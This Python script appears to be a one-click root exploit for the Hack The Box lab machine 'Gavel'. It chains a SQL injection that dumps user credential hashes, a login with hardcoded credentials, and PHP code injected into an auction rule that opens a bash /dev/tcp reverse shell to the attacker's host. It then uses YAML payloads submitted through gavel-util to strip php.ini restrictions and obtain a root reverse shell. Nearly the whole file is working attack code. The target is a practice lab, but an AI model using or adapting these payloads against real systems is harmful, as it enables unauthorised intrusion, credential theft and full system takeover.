#!/usr/bin/env python3

print("""
                                 -@@@@@%#                            
                                %@@@@@@@@@                           
                              =%@@%@@@@@@@%                          
                             +%%%%@@@@@%%@%*                         
                            :%%@@@%@@@%@@@%#                         
                            %%#@@@%%#%@@%@%#-                        
                           -@@@%%@%@@@@@%@%%=                        
                           =@%%%@@@@@@%%%@%%-                        
                          -+##%*#@@@@@%##%@%:                        
                             =#*%+#%#*+@@@@ =                        
                                #@@@%%##**+-                         
                         %@@@%@@@%%%%#-                              
                        #@@@@@%%%%%%%%%%%%%%.                        
                        %@@@@@@@@@%%%@@@@@@@%*                       
                        #@@@%@@@@@@@@@@@@@@@@@%.                     
                        .%@%@%@@@@%@@@%%@@@@@@%#                     
                        +@@@@%@%@@@@@%%%@@%@@@%=*                    
                       =%@%@%%%%%%%@@@@@@@@@%#@@+.                   
                      =@@@@%%%#%%@@@@@@@@@@@@%%@%                    
                     .@@@%@#%###%%@@@@@@@@@@%%*                      
                      :*%@@@%*%@%%@@@@@@@@@@%#%                      
                        =@@@%. .%@@@@@@@@@@@@#%+                     
                       .@@@@% =@@@@@@@@@@@@@@%#%-                    
                       =@@@@--%@@@@@@@@@@@%@@%#%#                    
                       #@@@#+%@@@@@@@@@@@@@@@%%%%                    
                       @@@%%%%@@@@@@@@@@@@@@%%%%%+                   
                      =@@#%%@@@@@@@@@@@@@@@@@%%%%%                   
                      #@# %%@@%@@@@@@@@@%%@@%@@%%#-                  
                     -@%.#@@@@@@@@@@@@@@@@@@@@@@@%%                  
                     %%+.%@@@@@%#@@@@@@@@%%@@@@@@%:                  
                    %@@--@@@@@@@@@%%%@@@@@@@@@@@@%                   
                   @@@+ -%@@@@@@@@@%#*%@@@@@@@@@%*                   
                   #%%%%-%%@@@@@@@@%%#%@@@@@@@@@%                    
                    #%=  *%@@@@@@@@%%##@@@@@@@@%-                    
                          %%@@@@@@@%%#*#%%%#*+-                      
                            -+#%%*+:   
                                    
""")

"""

HTB - Gavel
One-click root exploit routed through Burp Suite (127.0.0.1:8080)

- Logs in as auctioneer
- Injects RCE into auction rule
- Triggers bid to get www-data reverse shell
- su -> auctioneer
- Uses gavel-util + YAML payloads to:
    1) Overwrite php.ini (disable restrictions)
    2) Trigger root reverse shell to attacker

Usage:
    python3 gavel_oneclick_root.py <TARGET_IP>

Make sure:
    - Burp is running on 127.0.0.1:8080
    - Listener ports 9001 and 4444 are free

"""

import requests
import sys
import os
import time
import subprocess
import socket
import re
from urllib.parse import quote
import threading
import select
import warnings
import json
import html

# Ignore SSL warnings (if you ever flip this to https)
warnings.filterwarnings('ignore', message='Unverified HTTPS request')


class GavelOneClickRoot:
    def __init__(self, target_ip: str):
        self.target_ip = target_ip
        self.target = "gavel.htb"
        self.base_url = f"http://{self.target}"

        self.lhost = None
        self.auction_id = None
        self.www_shell = None
        self.root_shell = None

        # Add gavel.htb to /etc/hosts if missing
        self.update_hosts()

        # Setup Burp-routed session
        self.setup_session()

        # Ensure Burp is actually listening
        if not self.check_burp():
            print("[-] ERROR: Burp Suite proxy is not running on 127.0.0.1:8080")
            sys.exit(1)

        # Detect VPN IP (tun0 etc.)
        self.get_local_ip()

    # ----------------- Setup / helpers -----------------

    def setup_session(self):
        """Prepare a requests.Session that always goes via Burp."""
        self.proxies = {
            "http": "http://127.0.0.1:8080",
            "https": "http://127.0.0.1:8080",
        }
        self.session = requests.Session()
        self.session.proxies.update(self.proxies)
        self.session.verify = False
        self.session.trust_env = False  # ignore env proxy vars

    def check_burp(self) -> bool:
        """Quick TCP check if Burp is listening on 8080."""
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(2)
            res = s.connect_ex(("127.0.0.1", 8080))
            s.close()
            return res == 0
        except Exception:
            return False

    def update_hosts(self):
        """Ensure gavel.htb points to target_ip in /etc/hosts."""
        try:
            with open("/etc/hosts", "r") as f:
                if self.target not in f.read():
                    os.system(
                        f'echo "{self.target_ip} {self.target}" | sudo tee -a /etc/hosts > /dev/null 2>&1'
                    )
        except Exception:
            # If /etc/hosts can't be read, just continue and hope DNS works
            pass

    def get_local_ip(self):
        """Get LHOST (tun0 IP or fallback)."""
        # Try tun0 (HTB classic)
        try:
            cmd = "ip addr show tun0 2>/dev/null | grep 'inet ' | awk '{print $2}' | cut -d/ -f1"
            result = subprocess.check_output(cmd, shell=True).decode().strip()
            if result:
                self.lhost = result
                return
        except Exception:
            pass

        # Fallback: outbound to 8.8.8.8
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s.connect(("8.8.8.8", 80))
            self.lhost = s.getsockname()[0]
            s.close()
        except Exception:
            # Last resort: hardcode typical HTB subnet
            self.lhost = "10.10.16.17"

    def kill_existing_listeners(self):
        """Kill anything bound to 9001 / 4444."""
        print("[*] Cleaning up existing listeners...")
        os.system("fuser -k 9001/tcp 2>/dev/null")
        os.system("fuser -k 4444/tcp 2>/dev/null")
        time.sleep(1)

    def wait_for_shell(self, port: int, timeout: int = 20):
        """Generic TCP listener waiting for reverse shell."""
        listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

        # Try binding a few times in case port is stuck
        for _ in range(3):
            try:
                listener.bind(("0.0.0.0", port))
                break
            except OSError:
                os.system(f"fuser -k {port}/tcp 2>/dev/null")
                time.sleep(2)
        else:
            return None

        listener.listen(1)
        listener.settimeout(timeout)

        try:
            conn, addr = listener.accept()
            print(f"[+] Connection received from {addr[0]}:{addr[1]} on port {port}")
            listener.close()
            return conn
        except socket.timeout:
            listener.close()
            return None

    # ----------------- SQLi test (prints credentials) -----------------

    def test_sqli_inventory(self):
        """
        Optional info/debug step:
        - Logs in as hacker123 / hacker123
        - Performs the known SQL injection on inventory.php
        - Prints any 'User: username:hash' lines it finds
        All via Burp.
        """
        print("\n[*] Testing SQL injection on inventory.php (info only)...")

        try:
            s = requests.Session()
            s.proxies.update(self.proxies)
            s.verify = False
            s.trust_env = False

            login_data = {
                "username": "hacker123",
                "password": "hacker123",
            }
            s.post(f"{self.base_url}/login.php", data=login_data)

            # Test SQL injection payload
            payload = "x`+FROM+(SELECT+CONCAT(username,0x3a,password)+AS+`'x`+from+users)y;--+-"
            sort_param = "\\?;--+-%00"

            url = f"{self.base_url}/inventory.php?user_id={payload}&sort={sort_param}"
            print(f"[*] SQLi URL (truncated): {url[:100]}...")

            r = s.get(url)
            if r.status_code != 200:
                print(f"[-] SQLi request failed with status: {r.status_code}")
                return

            print(f"[+] SQLi response length: {len(r.text)} chars")

            matches = re.findall(r">User:\s*([^<]+)<", r.text)
            if matches:
                print("\n[+] Extracted credentials from SQLi:")
                for m in matches:
                    print(f"    {m}")
            else:
                print("[-] No 'User:' matches found in SQLi response")
        except Exception as e:
            print(f"[-] SQLi test failed: {e}")

    # ----------------- Web-side exploitation -----------------

    def login_auctioneer(self) -> bool:
        """Login as auctioneer (midnight1) with realistic headers."""
        print("[*] Logging in as auctioneer...")

        headers = {
            "Host": self.target,
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": self.base_url,
            "Connection": "keep-alive",
            "Referer": f"{self.base_url}/login.php",
            "Upgrade-Insecure-Requests": "1",
            "Priority": "u=0, i",
        }

        data = "username=auctioneer&password=midnight1"
        headers["Content-Length"] = str(len(data))

        resp = self.session.post(
            f"{self.base_url}/login.php",
            data=data,
            headers=headers,
            allow_redirects=False,
        )

        return resp.status_code in (200, 302)

    def get_auction_id(self) -> bool:
        """Scrape an auction ID from admin page."""
        print("[*] Getting auction ID...")
        resp = self.session.get(f"{self.base_url}/admin.php")

        patterns = [
            r'value="(\d+)"',
            r'name="auction_id".*?value="(\d+)"',
            r"auction_id=(\d+)",
        ]

        for pattern in patterns:
            m = re.findall(pattern, resp.text)
            if m:
                self.auction_id = m[0]
                print(f"[+] Found auction ID: {self.auction_id}")
                return True

        print("[-] No auction ID found")
        return False

    def inject_rce_payload(self) -> bool:
        """Set auction rule to our reverse shell payload."""
        print(f"[*] Injecting RCE into auction {self.auction_id}...")

        # RCE payload for first shell (www-data → 9001)
        # (payload as you had it; just dynamic LHOST)
        rce_payload = (
            f"system('bash -c \"bash -i >& /dev/tcp/{self.lhost}/9001 0>&1\"'); return true;"
        )
        encoded_payload = quote(rce_payload)

        data = f"auction_id={self.auction_id}&rule={encoded_payload}&message="
        headers = {
            "Host": self.target,
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Content-Type": "application/x-www-form-urlencoded",
            "Content-Length": str(len(data)),
            "Origin": self.base_url,
            "Connection": "keep-alive",
            "Referer": f"{self.base_url}/admin.php",
            "Upgrade-Insecure-Requests": "1",
            "Priority": "u=0, i",
        }

        resp = self.session.post(
            f"{self.base_url}/admin.php",
            data=data,
            headers=headers,
            allow_redirects=True,
        )

        if "successfully" in resp.text.lower() or resp.status_code in (200, 302):
            print("[+] RCE injected successfully")
            return True

        print("[-] RCE injection may have failed")
        return False

    def visit_bidding_page(self):
        """Hit bidding.php to make sure Referer/cookies look normal."""
        print("[*] Visiting bidding page for referer...")

        headers = {
            "Host": self.target,
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Connection": "keep-alive",
            "Referer": f"{self.base_url}/admin.php",
            "Upgrade-Insecure-Requests": "1",
        }

        self.session.get(f"{self.base_url}/bidding.php", headers=headers)

    def trigger_bid(self) -> bool:
        """Submit a bid via multipart/form-data to trigger the rule."""
        print(f"[*] Bidding on auction {self.auction_id}...")

        boundary = "----geckoformboundary" + os.urandom(16).hex()

        body = (
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="auction_id"\r\n\r\n'
            f"{self.auction_id}\r\n"
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="bid_amount"\r\n\r\n'
            "50000\r\n"
            f"--{boundary}--\r\n"
        )

        headers = {
            "Host": self.target,
            "User-Agent": "Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0",
            "Accept": "*/*",
            "Accept-Language": "en-US,en;q=0.5",
            "Accept-Encoding": "gzip, deflate, br",
            "Referer": f"{self.base_url}/bidding.php",
            "Content-Type": f"multipart/form-data; boundary={boundary}",
            "Content-Length": str(len(body)),
            "Origin": self.base_url,
            "Connection": "keep-alive",
            "Priority": "u=0, i",
        }

        resp = self.session.post(
            f"{self.base_url}/includes/bid_handler.php",
            data=body,
            headers=headers,
        )

        try:
            result = json.loads(resp.text)
            print(f"[+] Bid response: {result.get('message', 'Unknown')}")
            return result.get("success", False)
        except Exception:
            print(f"[+] Raw bid response: {resp.text[:200]}")
            return "success" in resp.text.lower()

    # ----------------- Shell / privesc side -----------------

    def send_shell_commands(self, conn, commands, delay=0.5):
        """Helper to send a list of commands to a raw TCP shell."""
        for cmd in commands:
            conn.send((cmd + "\n").encode())
            time.sleep(delay)

    def escalate_to_root(self, www_conn):
        """
        From www-data shell:
        - move to /tmp
        - upgrade to TTY
        - su auctioneer
        - drop your exact YAML payloads via gavel-util to get root shell
        """
        print("[*] Escalating to root...")

        # 1. Go to /tmp and stabilize with a PTY (important for su)
        cmds = [
            "cd /tmp",
            "python3 -c 'import pty; pty.spawn(\"/bin/bash\")' || python -c 'import pty; pty.spawn(\"/bin/bash\")'",
        ]
        self.send_shell_commands(www_conn, cmds, 0.8)

        # 2. su -> auctioneer (password: midnight1)
        www_conn.send(b"su auctioneer\n")
        time.sleep(0.8)
        www_conn.send(b"midnight1\n")
        time.sleep(2.5)

        # Optional sanity check
        www_conn.send(b"id; whoami\n")
        time.sleep(1.0)

        # 3. Your php.ini bypass payload (same as you gave)
        print("[*] Creating php.ini bypass...")

        yaml1 = """cat << 'EOF_INI' > root.yaml
name: baby
description: Hacking ho raha hai
image: "data:image/png;base64,AA=="
price: 9999
rule_msg: "Hack ho gya"
rule: |
  file_put_contents('/opt/gavel/.config/php/php.ini', "engine=On\\ndisplay_errors=On\\nopen_basedir=/\\ndisable_functions=\\n");
  return false;
EOF_INI
/usr/local/bin/gavel-util submit root.yaml
"""
        www_conn.send(yaml1.encode() + b"\n")
        time.sleep(4)

        # 4. Your root reverse shell payload (same PHP code, dynamic LHOST)
        print("[*] Creating root payload...")

        yaml2 = f"""cat << 'EOF_SUID' > hexora2.yaml
name: baby
description: Hacking ho raha hai
image: "data:image/png;base64,AA=="
price: 9999
rule_msg: "ab tho pkka hack ho gya"
rule: |
  system('bash -c "bash -i >& /dev/tcp/{self.lhost}/4444 0>&1"'); return true;
  return false;
EOF_SUID
/usr/local/bin/gavel-util submit hexora2.yaml
"""
        www_conn.send(yaml2.encode() + b"\n")
        time.sleep(3)

        print("[+] Root payload submitted")

    def grab_flags(self, root_conn):
        """Quickly print user & root flags if possible."""
        print("[*] Grabbing flags...")
        time.sleep(2)

        root_conn.send(
            b"cat /home/auctioneer/user.txt 2>/dev/null; "
            b"echo '---'; "
            b"cat /root/root.txt 2>/dev/null\n"
        )

        try:
            root_conn.settimeout(3)
            output = b""
            while True:
                try:
                    chunk = root_conn.recv(4096)
                    if not chunk:
                        break
                    output += chunk
                except socket.timeout:
                    break

            out = output.decode("utf-8", errors="ignore")
            flags = re.findall(r"[a-f0-9]{32}", out)

            if len(flags) >= 1:
                print(f"\n[+] USER FLAG: {flags[0]}")
            if len(flags) >= 2:
                print(f"[+] ROOT FLAG: {flags[1]}")
            if not flags:
                print("[-] No flags found in output")
        except Exception as e:
            print(f"[-] Flag extraction failed: {e}")

    def interactive_shell(self, conn):
        """
        Drop into an interactive root shell over the socket.

        To fix your UX issues:
        - We send a few starter commands first: clear; pwd; ls
        - We also spawn a PTY on the remote side as root to improve layout.
        """

        # Prep the shell a bit so you immediately see something
        prep = (
            "python3 -c 'import pty; pty.spawn(\"/bin/bash\")' || "
            "python -c 'import pty; pty.spawn(\"/bin/bash\")'"
        )
        conn.send((prep + "\n").encode())
        time.sleep(1)
        conn.send(b"cd /\nclear\npwd\nls\n")
        time.sleep(1)

        print("\n[+] Dropping to interactive ROOT shell...")
        print("[!] Press Ctrl+C to exit\n")

        import tty
        import termios

        old_settings = termios.tcgetattr(sys.stdin)
        try:
            tty.setraw(sys.stdin.fileno())
            while True:
                r, _, _ = select.select([sys.stdin, conn], [], [], 0.1)

                if sys.stdin in r:
                    data = os.read(sys.stdin.fileno(), 1024)
                    if data:
                        conn.send(data)

                if conn in r:
                    data = conn.recv(4096)
                    if not data:
                        break
                    os.write(sys.stdout.fileno(), data)
        except KeyboardInterrupt:
            pass
        finally:
            termios.tcsetattr(sys.stdin, termios.TCSADRAIN, old_settings)

    # ----------------- Main flow -----------------

    def print_banner(self):
        print("=" * 60)
        print(" " * 15 + "GAVEL HTB - ONE CLICK ROOT")
        print("=" * 60)
        print(f"Target : {self.target} ({self.target_ip})")
        print(f"Attacker (LHOST): {self.lhost}")
        print("=" * 60)
        print("Usage:")
        print("    python3 gavel_oneclick_root.py <TARGET_IP>\n")
        print("Make sure:")
        print("    - Burp is running on 127.0.0.1:8080")
        print("    - Listener ports 9001 and 4444 are free")
        print("=" * 60)

    def run(self) -> bool:
        self.print_banner()

        # 0) Optional: show SQLi results for flex / debugging
        self.test_sqli_inventory()

        # Clean previous listeners
        self.kill_existing_listeners()

        # 1) Login
        if not self.login_auctioneer():
            print("[-] Login failed")
            return False
        print("[+] Login successful")

        # 2) Get auction ID
        if not self.get_auction_id():
            return False

        # 3) Start listeners
        print(f"\n[*] Starting root listener on {self.lhost}:4444...")
        root_thread = threading.Thread(
            target=lambda: setattr(self, "root_shell", self.wait_for_shell(4444, 60))
        )
        root_thread.daemon = True
        root_thread.start()

        print(f"[*] Starting web listener on {self.lhost}:9001...")
        www_thread = threading.Thread(
            target=lambda: setattr(self, "www_shell", self.wait_for_shell(9001, 20))
        )
        www_thread.daemon = True
        www_thread.start()

        time.sleep(2)

        # 4) Inject RCE into rule
        if not self.inject_rce_payload():
            print("[!] Continuing despite possible injection failure...")

        # 5) Visit bidding page (sets referer, etc.)
        self.visit_bidding_page()
        time.sleep(1)

        # 6) Trigger bid to fire RCE
        if not self.trigger_bid():
            print("[!] Bid may have failed, but RCE might still execute")

        # 7) Wait for www-data shell
        print("\n[*] Waiting for www-data shell (20 seconds)...")
        www_thread.join()

        if not self.www_shell:
            print("[-] No www-data shell received")
            print("[!] Try manually: nc -nlvp 9001")
            return False

        print("[+] Got www-data shell!")

        # 8) Escalate to root from www-data
        self.escalate_to_root(self.www_shell)

        # 9) Wait for root shell
        print("\n[*] Waiting for root shell (60 seconds)...")
        root_thread.join()

        if not self.root_shell:
            print("[-] No root shell received")
            print("[!] Try manually: nc -nlvp 4444")
            return False

        print("[+] Got ROOT shell!")

        # 10) Grab flags (optional)
        self.grab_flags(self.root_shell)

        # 11) Hand you an interactive shell (with nicer layout)
        try:
            self.interactive_shell(self.root_shell)
        except Exception as e:
            print(f"[-] Interactive shell failed: {e}")

        # 12) Cleanup sockets
        try:
            self.www_shell.close()
            self.root_shell.close()
        except Exception:
            pass

        print("\n[+] Exploit complete!")
        return True


if __name__ == "__main__":
    if len(sys.argv) != 2:
        print("Usage:")
        print(f"    {sys.argv[0]} <TARGET_IP>")
        print("\nExample:")
        print(f"    {sys.argv[0]} 10.10.11.42")
        print("\nMake sure:")
        print("    - Burp is running on 127.0.0.1:8080")
        print("    - Listener ports 9001 and 4444 are free")
        sys.exit(1)

    try:
        exploit = GavelOneClickRoot(sys.argv[1])
        exploit.run()
    except KeyboardInterrupt:
        print("\n[-] Interrupted")
        sys.exit(1)
    except Exception as e:
        print(f"\n[-] Error: {e}")
        sys.exit(1)